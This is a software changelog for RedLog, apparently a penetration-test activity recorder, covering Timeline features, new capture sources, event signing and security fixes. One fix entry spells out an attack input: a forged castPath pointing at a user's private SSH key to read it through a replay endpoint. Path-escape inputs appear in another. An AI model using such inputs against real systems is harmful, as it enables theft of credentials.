### P0-C — Zip Slip guard actually catches escape
- **Where**: `plugins/marketplace.ts:245, 327-337, +new assertNoTarEscape`
- **What**: `assertInsideDir` only walked INSIDE `scratchDir` — a tar
  entry with `../..` wrote OUTSIDE and never got checked. Prefix compare
  also used bare `startsWith` (`/foo` prefixes `/foobar`).
- **Fix**: new `assertNoTarEscape` runs `tar -tzf` pre-extract to
  enumerate entries and reject absolute paths + any `..` component.
  `assertInsideDir` prefix compare now uses `resolve(root) + sep`.
  Only runs for the default extractor (tests supply in-memory mocks).

### P0-D — /api/terminal/replay arbitrary file read
- **Where**: `api-server.ts:645-680` + `cast-slice.ts:42-46`
- **What**: `castPath` came from an attacker-inserted event's `data`,
  passed straight to `fs.readFileSync`. Any token holder could POST
  `session_start {castPath: "/…/.ssh/id_ed25519"}` and read the file
  via `/api/terminal/replay`.
- **Fix**: canonicalise `castPath` via `path.resolve`, reject anything
  not `isInsideDir(<project>/casts)`.

### P0-E — CORS `*` + Host allowlist
- **Where**: `api-server.ts:265-296`
- **What**: `Access-Control-Allow-Origin: *` on every response +
  no Host validation → DNS rebinding surface against 127.0.0.1.
- **Fix**: reflect Origin only for `app|file|http://localhost|127.0.0.1|[::1]`;
  reject any `Host` header outside `localhost / 127.0.0.1 / [::1]` with
  400 "bad host".

### P0-F — Append-only trigger covers every hash-contributing field
- **Where**: `db/events.ts:60-88` (`assertEventsAppendOnly`)
- **What**: trigger only listed `hash, prev_hash, data, id, timestamp,
  operator_id` — silently allowed UPDATE of `agent_type, hostname,
  session_id, engagement_id, source_ip, target_id, monotonic_ns,
  ntp_offset_ms, created_at, signature`. Chain hash catches these
  eventually but the append-only doc claim overstated coverage.
- **Fix**: DROP + CREATE (not IF NOT EXISTS) every project open so DBs
  installed pre-v0.6.93 get the extended column list. Idempotent.

### P0-G — cast-slice oversized bail
- **Where**: `cast-slice.ts:42-46`
- **What**: `oversized` flag was computed but `readFileSync` ran anyway —
  a 500 MB cast OOM'd the main process. Cap is 50 MB (matches write-
  time cap in terminal-manager); anything beyond is either attacker-
  planted or a corrupted install.
- **Fix**: `if (stat.size > MAX_CAST_BYTES) return null`. Tests still
  assert `truncated:false` via a small shim.

### Test updates
- `test/signing.test.ts`: tamper-signature test now DROPs the trigger,
  UPDATEs the signature, then reruns verify — simulates the "attacker
  bypassed the trigger via direct sqlite3 CLI" scenario. Trigger
  gets recreated on next `initDB`.

Tests: 358 unit / 17 e2e / build clean.

## v0.6.92 — 2026-08-05
W 專題 — 4 new capture sources, backend only. Grill Q7 option D.

### A. DNS query/response via mitmproxy addon
- `hooks/mitmproxy-addon.py` extended with `dns_message()` handler
- Requires `mitmproxy --mode dns@53` (or `dns@5353` non-priv) in addition
  to the existing HTTP mode; both handlers coexist
- Events: `agent_type: 'dns'` — `dns_query` + `dns_response` with `_causes`
  linking back to the query event (per-flow-id map like the HTTP addon)
- `data`: `query_name, query_type, query_id, transport, source_addr,
  response_code, answers[], duration_ms`
- Timeline `dns` lane already existed; extended `eventTitle` to render
  `DNS ⇒ example.com A` / `DNS ⇐ example.com A → 93.184.216.34 (5ms)`
- Removed `dns` from `EXTERNAL_ONLY_LANES` — it has a producer now

### B. Browser console via CDP
- `src/main/services/cdp-connector.ts` extended: HTTP-poll for tab list
  unchanged; NEW per-tab WebSocket subscription to `Runtime.consoleAPICalled`
  + `Runtime.exceptionThrown` + `Log.entryAdded`
- New `ws` npm dep (Node 20 in Electron 33 doesn't have reliable global
  `WebSocket`)
- Events: `agent_type: 'browser'`, subtypes `console_log / console_warn /
  console_error / console_info / console_debug / exception / log_entry`
- `data`: `url, host, tab_id, message, level, source, line_number, stack_trace`
- **500 ms dedup** on `(url, message, level, line_number)` — kills React
  dev-mode warning spam
- **Caps**: 2 KB message, 100-line stack
- **New Timeline lane `browser`** (color #f97316, between scanner + dns)
- Skips `about:blank / chrome:// / chrome-extension://`

### C. File I/O via chokidar
- New `chokidar` npm dep (cross-platform, well-maintained)
- New service `src/main/services/file-watcher.ts` + config
  `fileWatcher: { enabled, watchPaths[], ignorePatterns[] }`
- Opt-in (default off). Emits `agent_type: 'file_transfer'` with
  `data.source: 'file-watcher'` + subtypes `file_created / file_modified /
  file_deleted`
- Uses chokidar's `awaitWriteFinish: 500ms` to coalesce editor partial
  writes into single events; caps `depth: 8` on watchers
- Built-in ignore defaults: `node_modules/, .git/, dist/, out/, build/,
  .DS_Store, *.swp, *.swo, *.tmp, .#*, .redlog/`
- Settings UI: new File Watcher section (enable toggle + watch paths list
  + ignore patterns list)

### D. Process spawn tree — macOS/Linux via ps polling
- New service `src/main/services/process-monitor.ts`
- Polls `ps -eo pid,ppid,etime,command` every 500 ms; pid-diff algorithm
  emits `process_spawn` / `process_exit`
- Windows: emits one-shot `system.process_monitor_unsupported` advisory
  (visible reason why the lane stays empty)
- **New Timeline lane `process`** (color #f472b6, between scope + system)
- Budget: 1000 events/min. Overflow emits single
  `system.process_monitor_saturated` with the count instead of drowning
- Ignore self + Electron/redlog/node processes to avoid loops
- `ppid → REDLOG_TERMINAL_ID → session_start` correlation is a stub
  (`findCauseSession`) — reliable mapping needs SIP-elevated ptrace on
  macOS; kept as a hook so future release can fill it in without changing
  the emit surface

### Capture health integration
- `capture-health.ts` now tracks all 4 sources: `dns`, `browser-console`,
  `process-monitor`, `file-watcher`
- Contribute to `partial` / `dark` verdicts + Dashboard CaptureHealthCard
  rows

### Tests
- `test/process-monitor.test.ts` — 10 tests: `parsePsLine()` /
  `diffProcs()` (spawn/exit, ignore list, pid reuse race, mixed diffs)
- `test/file-watcher.test.ts` — 5 tests: lifecycle state machine

### Design notes
- **DNS `_causes`**: mitmproxy addon reads the RedLog API's 201 response
  body (the full event) to grab the query's event id, then stamps
  `_causes: [query_id]` on the response event
- **Browser color collision**: `#f97316` matches `loot` — legend clash
  noted, follow-up welcome
- **Process→shell correlation stub**: `findCauseSession()` returns null
  today; Timeline-side wall-clock proximity is the fallback until
  ptrace-based mapping lands
- **File watcher IPC**: reuses existing `config:save` flow instead of a
  dedicated `fileWatcher:configure` handler — matches how clipboard +
  screenshot restart on config change

### Verified
- macOS (Darwin 25.6.0) — full path
- Linux — same POSIX `ps` flags, should work; not tested
- Windows — only the unsupported-advisory branch exercised

Tests: **358 unit** (+15 from new tests) / 17 e2e / build clean.

## v0.6.91 — 2026-08-05
Timeline UX bundle — the 7 items from the `/grill-me` session's Q9/Q10
axes. All renderer / IPC; no chain touch.

### `/` inline search
- Press `/` (not in an input) → header search input opens.
- Filters events by `command / url / host / title / subtype / marker
  title / operator id` (case-insensitive substring).
- Non-matches dim to opacity 0.15.
- Escape clears + closes.
- Persist last query in `localStorage[redlog-timeline-filter-query]`.
- Mutually exclusive with focus chain mode + anomaly filter.

### Follow mode
- Auto-scroll when at right edge and new events arrive.
- Header badge `🔴 LIVE` when at right edge / `⏸ Xm behind` otherwise.
- Click badge → jump to now + re-enable follow.
- `⏸/▶` toggle in the badge area.
- Persist in `localStorage[redlog-timeline-follow-mode]`.

### ⌘K fuzzy palette
- Global ⌘K (or Ctrl+K) opens a centered modal fuzzy searcher — but
  only in Timeline view; other views still route ⌘K to the sidebar
  Search (via new `redlog-timeline-palette` custom event).
- Search across events + markers + operator names + hosts.
- Substring scorer (earlier position wins, newer timestamp tiebreak).
- `↑/↓/Enter/Esc` + hover highlight.

### Bookmarks / saved views
- Per-project `views.json` at `<projectPath>/views.json`.
- New IPC: `views:list / views:save / views:delete` in
  `src/main/index.ts` (+ preload wrapper + env.d.ts types).
- Timeline header "Views" dropdown: save current state (name, zoom,
  timeStart/timeEnd, hiddenLanes, filterQuery), restore on click,
  delete via ⋯ menu.

### Session boundary dividers
- Vertical dashed lines at every terminal session start/end with
  `term-<id.slice(0,4)>` label + faint lane-tinted band between them.
- Diagonal-striped background for every recording paused↔resumed pair
  with `⏸ paused` label.
- Toggle in header, default on. Persist in
  `localStorage[redlog-timeline-session-dividers]`.

### Timezone toggle
- Header dropdown: Local / UTC / Project-configured
  (`config.engagement.timezone`).
- New `formatTs(ms, tz, projectTz, style)` helper routes every
  timestamp render (axis ticks, cluster popover, event list, detail
  panel timestamp).
- Invalid IANA name → silent fallback to Local.
- Project option disabled when unset.
- Persist in `localStorage[redlog-timeline-tz]`.

### Persistent state extension
Added to the existing localStorage bag:
- `redlog-timeline-filter-query`
- `redlog-timeline-follow-mode`
- `redlog-timeline-session-dividers`
- `redlog-timeline-tz`
- `redlog-timeline-focus-event` (selected event id restored on first mount)
- `redlog-timeline-zoom`
- `redlog-timeline-hidden-lanes`

### Notable design decisions
- **Shared dim mode via effects, not enum** — focus / anomaly / `/`
  filter each have heterogeneous payloads; three effects clear the
  other two on activation instead of a single `dimMode` union.
- **Session boundary reconstructs start time from `session_end.data.durationMs`**
  because `shell.session_start` is filtered by `isHousekeeping`.
- **Follow mode has 10px slop** for `atRightEdge` detection + a
  1-second `now` tick to keep "⏸ Xm behind" live between event
  arrivals.
- **Views IPC preload wrapper is optional** in the type contract so
  the smoke-test bridge (which doesn't mock `views`) still renders;
  Timeline detects missing API and disables the dropdown gracefully.

Tests: 343 unit / 17 e2e / build clean.

## v0.6.90 — 2026-08-05
Timeline `_causes` visualisation UI — the frontend companion to v0.6.89's
backend producer wiring. UX bundle (`/`-search / follow / ⌘K / bookmarks /
tz toggle / session dividers) shifts to v0.6.91.

### Detail-panel chips
- **`▶ Caused by`**: renders `data._causes` as clickable chips using the
  in-memory event map. Chip click → jump + focus the referenced event.
- **`▼ Effects (N)`**: reverse-computed on mount by iterating all events;
  shows up to 20 chips + `+M more effects` footer beyond that.
- **Broken-link tag**: when a `_causes` id doesn't resolve (event
  sanitized / not loaded / forged), chip renders red with
  `event <id.slice(0,8)>… not found — chain broken`.

### Focus chain mode
- Press **`f`** to enter focus mode: anchors on the selected event,
  BFS-walks `_causes` upstream + `effectsById` downstream (depth 20).
- Non-chain events dim to opacity 0.15; chain events keep normal opacity
  + get a slim ring in the anchor's lane color.
- Top-right badge `🔗 Focus chain (N events)` + `×` to exit; `f` or
  Escape also exits.
- Anchor id persisted in `localStorage[redlog-timeline-focus-anchor]`;
  restored on mount if the event still exists in the map.

### Anomaly badges on event dots
- `⚠` `_clock_anomaly` · `🔄` `recovered` (orphan session) · `📮` `recovered_from_spool` · `🗑️` `screenshot_deleted / cast_pruned / screenshot_pruned` · `⚓✗` `anchor_failed` · `⛓️‍💥` chain broken (from full verify)
- Tiny bubble on top-right corner of the dot; full list + reasons on
  hover tooltip; also rendered as a chip row in the detail panel.

### Anomaly filter chip
- Header chip `⚠ Anomalies (N)` — click to filter Timeline to only
  events with any badge; non-matches dim to opacity 0.15.
- Mutually exclusive with focus chain mode (enabling one clears the
  other).
- Persisted in `localStorage[redlog-timeline-anomaly-filter]`.

### Broken-chain highlighting after full verify
- New `src/renderer/src/lib/verifyResultCache.ts` — module-level cache
  for the last `FullVerifyResult`. Settings' Verify button writes to
  it + dispatches a `redlog-timeline-verify-updated` window event.
- Timeline reads on mount + on event; when `brokenAtEventId` is set:
  - `⛓️‍💥` badge on the broken row
  - Faint red-tinted band behind all events with `createdAt >= brokenEvent.createdAt`
  - Top banner `⛓️‍💥 Chain broken at event <id.slice(0,8)>…` with a
    Dismiss button (state-only dismiss; cache stays; next mount shows
    the banner again unless a fresh verify passes)

Tests: 343 unit / 17 e2e / build clean.

## v0.6.89 — 2026-08-05
Chain-integrity backend release. Design decisions from the exhaustive
`/grill-me` session locked here + shipped. Timeline UI for `_causes`
visualisation (detail chips + focus chain mode + anomaly badges +
broken-chain highlight) explicitly deferred to v0.6.89.5 to keep this
release testable in one bite.

### `_causes` causal-link model (Q3–Q6)
- **Every event carries an optional `data._causes: [event_id]` array.**
  Hashed by the canonical serialisation (v0.6.88 P0-A) so causality is
  tamper-evident. Old events not backfilled.
- **12 producers wired** (Tier 1 + Tier 2):
  - `shell.command_end._causes = [command_start.id]` via api-server
    in-memory map keyed on `(terminal_id, pid, command)`
  - `scanner.http_response / http_error / http_request_dropped._causes = [http_request_start.id]` via `flow_id` map
  - `shell.session_end._causes = [session_start.id]` (terminal-manager tracks startEventId per session)
  - `system.screenshot_deleted._causes = [source_screenshot.id]` (rename of existing `source_event`)
  - `system.cast_pruned._causes = [session_end.id]` (retention.ts looks up by castPath)
  - `system.screenshot_pruned._causes = [screenshot.id]` (same lookup by filename)
  - `loot._causes = [command_end.id]` — loot detector split into
    `findMatches()` + `emit()`; api-server calls `findMatches` for the
    redaction denylist, then `emit()` after the shell event is inserted
    so `_causes` points at the right row
  - `pivot / cleanup / file_transfer / pivot(close)._causes = [shell_event.id]`
  - `screenshot._causes = [marker.id]` when the screenshot was triggered
    by ⌘⇧M — marker id flows through `screenshot.capture(causeEventId)`
- New `src/core/causes-resolver.ts` for the api-server maps (bounded 10k
  entries with LRU eviction — matches mitmproxy's 5-min TTL).

### Per-event Ed25519 signature (v0.6.88 deferred P0-C)
- **Keys at `~/.redlog/keys/<operator_id>.key` + `.pub`** (mode 0600 on
  POSIX), overridable via `REDLOG_KEYS_DIR` for tests.
- **Signature covers the canonical JSON** (same input the hash covers) —
  raw 64-byte Ed25519 signature stored as base64 in new `events.signature`
  column (nullable, no backfill).
- **Public key stored in `operators.signer_pub_key`** — verify never
  needs disk access to walk history.
- **Auto-keygen** on `createOperator` + backfill on `updateOperatorToken`
  when the operator's `signer_pub_key` is null (rotation moment reads
  as "operator touched their account").
- **`verifyChainFull` walks each row's signature** — rows with sig +
  operator pubkey verify; missing sig/pubkey → `unsignedCount++` (not a
  failure); failed sig → hard fail with `brokenAtEventId` set.
- New file `src/core/signing.ts`. Uses Node's built-in `crypto` via JWK
  (no new deps).

### Read-path sampling verify (v0.6.88 deferred P1-A)
- **`verifyRandomSample(count = 50)`** in `chain-anchor.ts`: picks K
  random rows, verifies hash + prev_hash link (skips null prev_hash
  legacy migration state).
- **On project open**: runs a 100-sample. On failure, pins
  `capture:health` verdict to `dark`, emits `system.chain_sample_broken`
  audit event.
- **Every 5 minutes**: runs a 50-sample.
- **`capture:health` extended**: `lastSampleBroken` (60-min TTL) +
  `lastSampleOkAt`. Broken sample beats DB write failure in verdict
  precedence (chain tamper is worse than a live write error).
- **Dashboard** events StatCard sub-line appends `· sampled Xm` (or
  `· sample BROKEN` in red) after the existing `· ⚓ Xh` anchor age.

### stdout / stderr split (X)
- **New `redlog-run` bash function** in `hooks/shell-preexec-hook.sh`:
  wraps a command, splits stdout/stderr into temp files, emits
  `command_end` with structured `stdout / stderr / stdout_bytes / stderr_bytes / stdout_truncated / stderr_truncated` fields (100 KB cap each). Passthrough
  to the operator's terminal preserved.
- **Standard preexec/precmd flow unchanged** — POSIX shells can't cleanly
  split streams from preexec so the wrapper is opt-in.
- **api-server loot detector now scans stdout + stderr + legacy output**;
  redaction loop also covers the new fields.
- **Timeline detail panel**: `CollapsibleStream` component with colored
  disclosure header (emerald / amber / zinc), byte badges via `formatBytes`,
  truncation warning, "Copy full" for >4 KB content. `MetadataGrid`
  shows exit_code / duration_sec / cwd / pid / terminal_id / source.
  Legacy captures render in a "output (mixed)" section — no regression.

### Deferred to v0.6.89.5
- Detail-panel `▶ Caused by / ▼ Effects` chips + click-to-jump (Q4 A)
- Focus chain mode (`f` shortcut — Q4 D)
- Anomaly badges on event dots (T1)
- Anomaly filter chip (T2)
- Broken-chain highlighting after full verify (T3)

Tests: 343 unit (+16 vs v0.6.88 — sampling + signing) / 17 e2e / build clean.

## v0.6.88 — 2026-08-04
Audit-log integrity batch — 6 of 8 planned items landed. Per-event Ed25519
signature (P0-C) and read-path sampling verify (P1-A) deferred to v0.6.89 —
both need proper key-management + test infra design.

### P0 — chain integrity
- **Canonical JSON hash** (`src/core/db/events.ts` `canonicalStringify`):
  new events hash over sorted-key serialisation instead of insertion-order
  `JSON.stringify`. Export/import round-trips no longer risk hash mismatch
  from key reordering. Additive — verifyChainFull tries the canonical shape
  first, falls back to the legacy JSON shapes for pre-v0.6.88 rows. No
  migration needed.
- **`/api/events` strips forged operator id** (`src/core/api-server.ts`):
  any `operator_id` / `operatorId` in the request body or `data` payload
  is deleted before hashing; the operator is resolved solely from the
  Bearer token. A warning line lands in stderr with the offender's remote
  address for later attribution.

### P1 — anti-tamper
- **Append-only enforcement** (`src/core/db/events.ts` `assertEventsAppendOnly`,
  `db/index.ts`): SQLite triggers `no_delete_events` + `no_update_events_hash`
  installed on every `initDB`. `DELETE FROM events` or `UPDATE` of any
  immutable field (`hash`, `prev_hash`, `data`, `id`, `timestamp`,
  `operator_id`) now raises `RAISE(ABORT, …)` instead of silently
  corrupting the chain. Idempotent — replays are safe.

### P2 — observability
- **Insert-time clock-anomaly producer** (`src/core/db/events.ts`
  `detectClockAnomaly`): NTP offset > 30s or monotonic-ns regression
  within the same session or wall-clock backwards jump > 60s → the anomaly
  is stashed in `data._clock_anomaly` before hashing so a later attacker
  can't strip it without a hash mismatch. verifyChainFull picks it up and
  Timeline can visually flag the row.
- **OTS anchor failure logging** (`src/core/chain-anchor.ts`): when
  `anchorNow` returns status='failed' (all calendars rejected), a
  `system.anchor_failed` audit event lands so the chain records why the
  anchor didn't renew (deliver bundles carry the reason).
- **Dashboard last-anchor-age badge** (`src/renderer/src/App.tsx`):
  events StatCard sub-line now shows `⚓ 3h` (green <2h, amber <24h, red
  24h+ or last status=failed). Polls every 60s + on new event. Operators
  spot a stalled OTS submission at a glance.

### P3 — ordering
- **Session-cross monotonic prefix** (`src/core/db/events.ts` `padMonoNs`):
  monotonic_ns now lands as `${bootMsPad14}-${nsPad20}` (35 chars). SQL
  `ORDER BY monotonic_ns` sorts by boot-epoch first, then in-process ns,
  so events across app restarts no longer mis-order. verifyChainFull's
  clock-anomaly detector strips the prefix before comparing; cross-process
  comparisons skip anomaly detection entirely (they're not comparable).

### Deferred to v0.6.89
- **P0-C: per-event Ed25519 signature** — needs per-operator key-store
  design (OS keychain? file-based? key rotation?) and rework of chain-verify
  to check signatures. Would be ~500 LoC + tests.
- **P1-A: read-path sampling verify** — needs threshold picking, periodic
  loop design, verdict wiring into `capture:health`. Would be ~300 LoC.

Tests: 327 unit / 17 e2e / build clean.

## v0.6.87 — 2026-08-04
Twelve UX + hygiene items in one release: 5 remaining audit fixes, 2
retention sweeps, right-click Timeline marker, Timeline slice export,
session replay scrubber, in-app full-chain verify, and the
mitmproxy addon split into request-start + response events.

### A — audit remainders
- **NTP clock-jump-backward pager fix** (`src/core/db/events.ts`,
  `Timeline.tsx`): pager now anchors on `created_at` (monotonic within a
  run) instead of `min(timestamp)` (wall-clock — can regress on NTP
  correction). New `queryEvents({ beforeCreatedAt })` param.
- **Shell hook local spool** (`hooks/shell-preexec-hook.sh`,
  `src/main/index.ts`): commands run in an external shell while RedLog is
  closed spool to `~/.redlog/pending/*.json` (capped at 5000 files) and
  replay on next project open with `data.recovered_from_spool=true`.
- **MCP operator id configurable** (`src/main/index.ts`, Settings):
  `mcp:setupToken({ name? })` now accepts a per-agent name that becomes
  `mcp-<slug>`, so Claude Desktop, OpenCode, Codex, etc. each get their
  own operator + attribution. `mcp:info` returns the registered agent list.
- **`sessionId` regenerates per project open** (`src/core/db/index.ts`,
  `events.ts`): `resetSession()` fires from `initDB` so events written after
  a project switch belong to a fresh session.
- **Orphan-session recovery paginate** (`terminal-manager.ts`): replaced
  the 5000-row-double-query with a `LEFT JOIN` NOT EXISTS SQL, so big
  engagements with many terminal sessions get every orphan.

### B — retention
- **`.cast` + screenshot retention sweep** (`src/core/retention.ts` new,
  `config.ts`): opt-in `terminal.castKeepDays` + `screenshots.keepDays`.
  Sweep runs on project open. Event row stays in the chain; per-deletion
  audit event `system.cast_pruned` / `system.screenshot_pruned` records
  the removal.

### C — Timeline UX
- **Right-click Timeline background → drop marker at timestamp** (`Timeline.tsx`,
  `EventMarker.tsx`, `App.tsx`): the marker is created at `Date.now()`
  (chain honesty) with `data.atTimestamp` carrying the target moment.
  Marker rows render at `atTimestamp` on the Timeline via new `displayTs()`.
- **Timeline slice export** (`data:exportTimelineSlice` IPC): "⬇ Export slice"
  header button captures the current minimap viewport as
  `exports/redlog-timeline-<ts>.json` (events + window bounds). Bug-bounty
  writeups get attack-moment evidence with one click.

### D — replay
- **Session replay scrubber** (`Timeline.tsx` `SessionReplayPlayer`): xterm-
  backed replay with Play/Pause, seek bar, ±5s, 0.5×/1×/2×/4× speed, elapsed
  vs total timestamp. Idle gaps capped at 3s/speed so long AFK stretches
  don't freeze the player. ANSI escapes render properly (was ANSI-stripped
  `<pre>` before).

### E — audit UX
- **In-app full-chain verify** (Settings ▸ Audit): new "Verify full chain"
  button walks every event, recomputes each hash, checks `prev_hash`, and
  displays a detail card: walked count, broken-at (if any), current head,
  anchor-match, clock-anomaly count. Delivery-ready.

### F — mitmproxy split
- **`http_request_start` + `http_response` events** (`hooks/mitmproxy-addon.py`):
  request no longer waits for response — Timeline shows in-flight requests
  the moment they leave. Request-body preview captured on the start event.
  `error()` handler now includes `duration_ms`.
- **TTL sweep for orphaned flows** (5min): when a request never gets a
  response or error (TCP RST, client cancel, mitmproxy killed), the sweep
  emits `http_request_dropped` with `age_sec` so the audit log records the
  gap. Timeline `case 'scanner'` renders all four subtypes distinctly.

Tests: 327 unit / 17 e2e / build clean.

## v0.6.86 — 2026-08-03
Timeline recording pipeline round 2 — data-quality (P1) + perf (P2) +
observability (P3). All ten audit follow-ups from v0.6.85's review landed.

### P1 — data quality
- **`isHousekeeping` pushed to SQL** (`src/core/db/events.ts`): renderer used
  to fetch 200 rows and filter to ~30 visible client-side, which meant the
  pager marked itself "all loaded" every time fewer than 200 came back.
  New `queryEvents({ excludeHousekeeping: true })` applies a `HOUSEKEEPING_SQL`
  predicate at the DB layer; Timeline uses it for both initial + paginated
  fetches. +1 regression test.
- **Cross-source shell↔agent dedup**: a Claude Code hook (`agent`) shelling
  out to `ls` also got caught by `shell-preexec-hook.sh` (`shell`),
  producing two rows for the same intent. Dedup now matches across
  `('shell','agent')` when `(command, subtype, terminal_id)` or
  `(command, subtype, pid)` line up within 2 s. Unrelated agents running
  the same command at the same time are NOT collapsed (different pid/tid).
  +3 regression tests.
- **`monotonic_ns` padded to 20 chars**: SQLite TEXT ORDER BY is
  lexicographic, so `'999' > '1000'`. Now padded with leading zeros so
  SQL sort is numeric. Renderer already compared as BigInt — this only
  affects SQL. Covers ~317 years. +1 test.

### P2 — perf
- **rAF-coalesced onNew in Timeline**: was doing
  `Array.from(map.values()).sort()` per incoming event; a ~100 events/s
  mitmproxy burst with 5k loaded ≈ 40k comparisons per event and 100
  React renders per second. Now the handler just drops into the map and
  schedules a single rebuild-and-render per animation frame.
- **`queryScopeFilteredEvents` SQL predicate**: pushed the "no target and
  not on the allow-list" filter down to SQL rather than loading 100k rows
  into memory to drop most of them. Pattern matching for user-supplied
  scope patterns stays in JS.

### P3 — observability
- **StatusBar toasts on capture-health degradation**: on the first
  `healthy → partial/dark` transition after mount, fires a warning toast
  with the failing source and (if a DB error is live) the truncated
  message. Previously the operator had to be looking at the tiny colour
  dot to notice.
- **DB write failures surface in `capture:health`**: the bare `catch {}`
  in clipboard-monitor, screenshot-agent, cdp-connector, and
  `finaliseSession` (terminal-manager) previously ate SQLITE_BUSY /
  disk-full / project-closed silently. Each now forwards to
  `noteDbError(source, err)`; a live error (within 60 s TTL) pins the
  verdict to `dark` and shows up on the StatusBar tooltip.
- **Orphan-session recovery on project open**: scans for
  `shell.session_start (source=builtin-terminal)` rows without a matching
  `session_end` and writes a synthetic `session_end` tagged
  `recovered=true`. Recovers the audit chain's close signal when the
  prior app run crashed or was force-killed mid-write.
- **External-only lane chip tooltip**: `dns` / `credential_use` /
  `c2_checkin` had no built-in producer, so their disabled chips read as
  "empty" — misleading. New tooltip explains they're only populated by
  external agents via `/api/events`. Adds `timeline.laneExternalOnly`
  i18n string.
- **`event-registry` wired to Timeline lanes**: was a dead facade — a
  plugin registering `{ agentType: 'burp', lane: 'scanner' }` still had
  its rows bucketed into `system`. Timeline now queries
  `plugins.eventTypes()` on mount and threads the mapping through
  `toLane()`.

Tests: 327 unit (was 322, +5) / 17 e2e / build clean.

## v0.6.85 — 2026-08-02
Timeline recording pipeline audit fallout: 1 P0 data-loss bug + 2 P1
surface bugs + 5 P2 UX/correctness items.

### P0 — data-loss (verified)
- **Shell dedup dropped `command_end` for fast commands** (`src/core/db/events.ts`):
  the 2000 ms `data LIKE '%"command":"..."%'` dedup matched on the raw JSON
  blob without regard for subtype. A `command_end` fired ~10 ms after
  `command_start` looked like a duplicate, so `insertEvent` returned `null`.
  Downstream damage: `collapseCommandPairs` never fired (Timeline showed an
  in-flight `$ ls` with no exit code), `/api/terminal/replay` broke, pivot-
  close detection broke. Fix: key structurally on
  `(subtype, command, terminal_id)`; parse each candidate row's JSON and
  compare fields exactly. +2 regression tests (`test/events.test.ts`).

### P1 — silent-fail surfaces
- **`eventBus.pause()` now actually gates ambient capture writes.** Previously
  it only muted the IPC broadcast — clipboard, screenshot (periodic), and CDP
  navigation kept writing to the DB during "recording paused". Gated at the
  three ambient sources (`clipboard-monitor.ts`, `screenshot-agent.ts` —
  manual captures still land — and `cdp-connector.ts`). Audit chain writes
  (markers, session boundaries, hook-driven shell events) still land, which
  is the intended semantic.
- **StatusBar recording dot reflects capture-health.** Was always a pulsing
  red regardless of whether any source was actually feeding events. Now
  polls `capture:health` every 30 s and colors the dot: red pulsing =
  healthy, amber pulsing = partial (some sources idle 10+ min), solid amber
  = dark (nothing has fed events). Tooltip explains the cause. Adds
  `statusBar.captureDark` / `statusBar.capturePartial` i18n strings.

### P2 — UX / correctness
- **New `scanner` lane** (`Timeline.tsx`): mitmproxy `http_request` /
  `http_error` events were falling into the `system` housekeeping lane
  (violet, positioned after `http_navigation`). Adds `timeline.scanner` label.
- **Cluster popover cap** — a mitmproxy burst filled the popover with
  thousands of buttons. Capped at 50 items with a "+N more — zoom in to see
  individually" footer.
- **Cluster-jump zoom is span-relative** — was hardcoded 8×, which
  over-zoomed 5-event bursts and under-zoomed 500-event ones. Now computes
  from the cluster's own time span so every burst splits cleanly.
- **Popover viewport clamp** — was clamped only to `TRACK_W`, so on a
  wide-zoom track the popover could render off-screen. Now clamps against
  the visible scroll window (`scrollLeft + clientWidth`).
- **Ordering: monotonic-ns tiebreak** — sort was wall-clock only, so two
  events sharing a millisecond had implementation-defined order and could
  swap between page loads. Comparator now falls back to `monotonic_ns`
  (compared as BigInt), then event id. Renderer `RedLogEvent` type gains
  `monotonicNs` + `ntpOffsetMs`.
- **`<TimelinePanel key={project.id}>`** — a mid-session project switch (once
  the in-app switcher lands) would have leaked `eventsMapRef` across projects;
  keyed remount prevents it.

322 unit / 17 e2e / build clean.

## v0.6.84 — 2026-08-02
Timeline UX fixes surfaced from user testing + a matching E2E expansion so
the two clicked-through bugs stay fixed.

- **Cluster popup click regression fixed** (`Timeline.tsx`): the
  scroll-track `mousedown` handler was closing the popup and starting a
  drag on the same mousedown that would have led to the popup
  button's `click`, so the click never fired. The handler now bails
  when the target is inside `[data-timeline-popup]` (added to the
  popup container), and lets React's synthetic click deliver
  normally. This is the "點擊後不會轉跳到該項目" bug the user
  reported twice.
- **Resizable detail panel** (`Timeline.tsx` + i18n): the bottom
  detail panel now has a 4-px drag handle above it (cursor: row-resize)
  that persists the chosen height to `localStorage`
  (`redlog-timeline-detail-h`). Double-click resets to default.
  Bounds: 80 – 2000 px.
- **E2E flow coverage (11 → 17)**: new `e2e/recording-flow.spec.ts`
  (+3 tests: recording start/stop lifecycle + StatusBar reflection),
  extended `marketplace-flow.spec.ts` (+1: publisher auto-fill banner),
  extended `cloud-share-flow.spec.ts` (+2: HTTPS backend persistence +
  inline error surface). Adds `marketplace:testSetIndex` IPC gated on
  `REDLOG_E2E === '1'` plus targeted `data-testid` attributes on
  StatusBar/Settings so specs anchor on stable selectors.
- unit tests: 320 pass / e2e: 17 pass / build clean.

## v0.6.83 — 2026-08-01
Closes 4 of 5 P2 Windows audit items and adds targeted regression tests
for the v0.6.82 P0/P1 fixes so a future Windows CI run catches drift.

- **shell/install.ps1** (new): PowerShell counterpart to `install.sh`.
  Writes `%USERPROFILE%\.redlog\shell-hook.ps1` and prints the exact
  `$PROFILE` one-liner. Matches the copy in `docs/windows-setup.md`.
  Audit **P2-1**.
- **cloud-share.ts tar.exe ENOENT**: Windows Server 2016 / pre-1803
  Windows 10 don't ship `tar.exe`. The bare `tar.exe exit null:` now
  becomes an actionable error message pointing operators at the
  Windows-update / git-for-windows fallback. Audit **P2-3**.
- **hooks-manager autoUpgrade CRLF-safe compare**: byte-equality
  compare was defeated by a Windows editor rewriting the installed
  `.sh` copy with CRLF, causing an unnecessary heuristic re-check. Now
  normalises `\r\n → \n` on both sides before compare. Audit **P2-4**.
- **browser-launcher LOCALAPPDATA candidates**: added the per-user
  Chrome / Edge / Brave paths (`%LOCALAPPDATA%\Google\Chrome\Application\
  chrome.exe` etc.) — non-admin Chrome installs default there and were
  invisible to the browser detector. Audit **P2-5**.
- **P2-2 already covered**: the v0.6.82 shell-source Windows-refusal
  branch makes the `bash.exe` (WSL stub) case a no-op; the button
  can't fire the corrupting code path. No standalone fix needed.
- **test coverage** (306 → 320, +14):
  - `test/paths.test.ts` (new, +11): every `isInsideDir()` edge — exact
    match, nested file, `..` escape, prefix-sibling attack, drive-letter
    case-fold, mixed separators, different-drive rejection, POSIX
    case-sensitivity, empty rel. Uses `path.win32` / `path.posix`
    explicitly so the Windows cases run correctly on macOS.
  - `test/hooks-manager.test.ts` (+3): Windows shell-source refusal
    returns `{success:false}` with a `docs/windows-setup.md` / `$PROFILE`
    pointer; unknown plugin id still fails uniformly. `pretendPlatform()`
    swaps `process.platform` in-place.

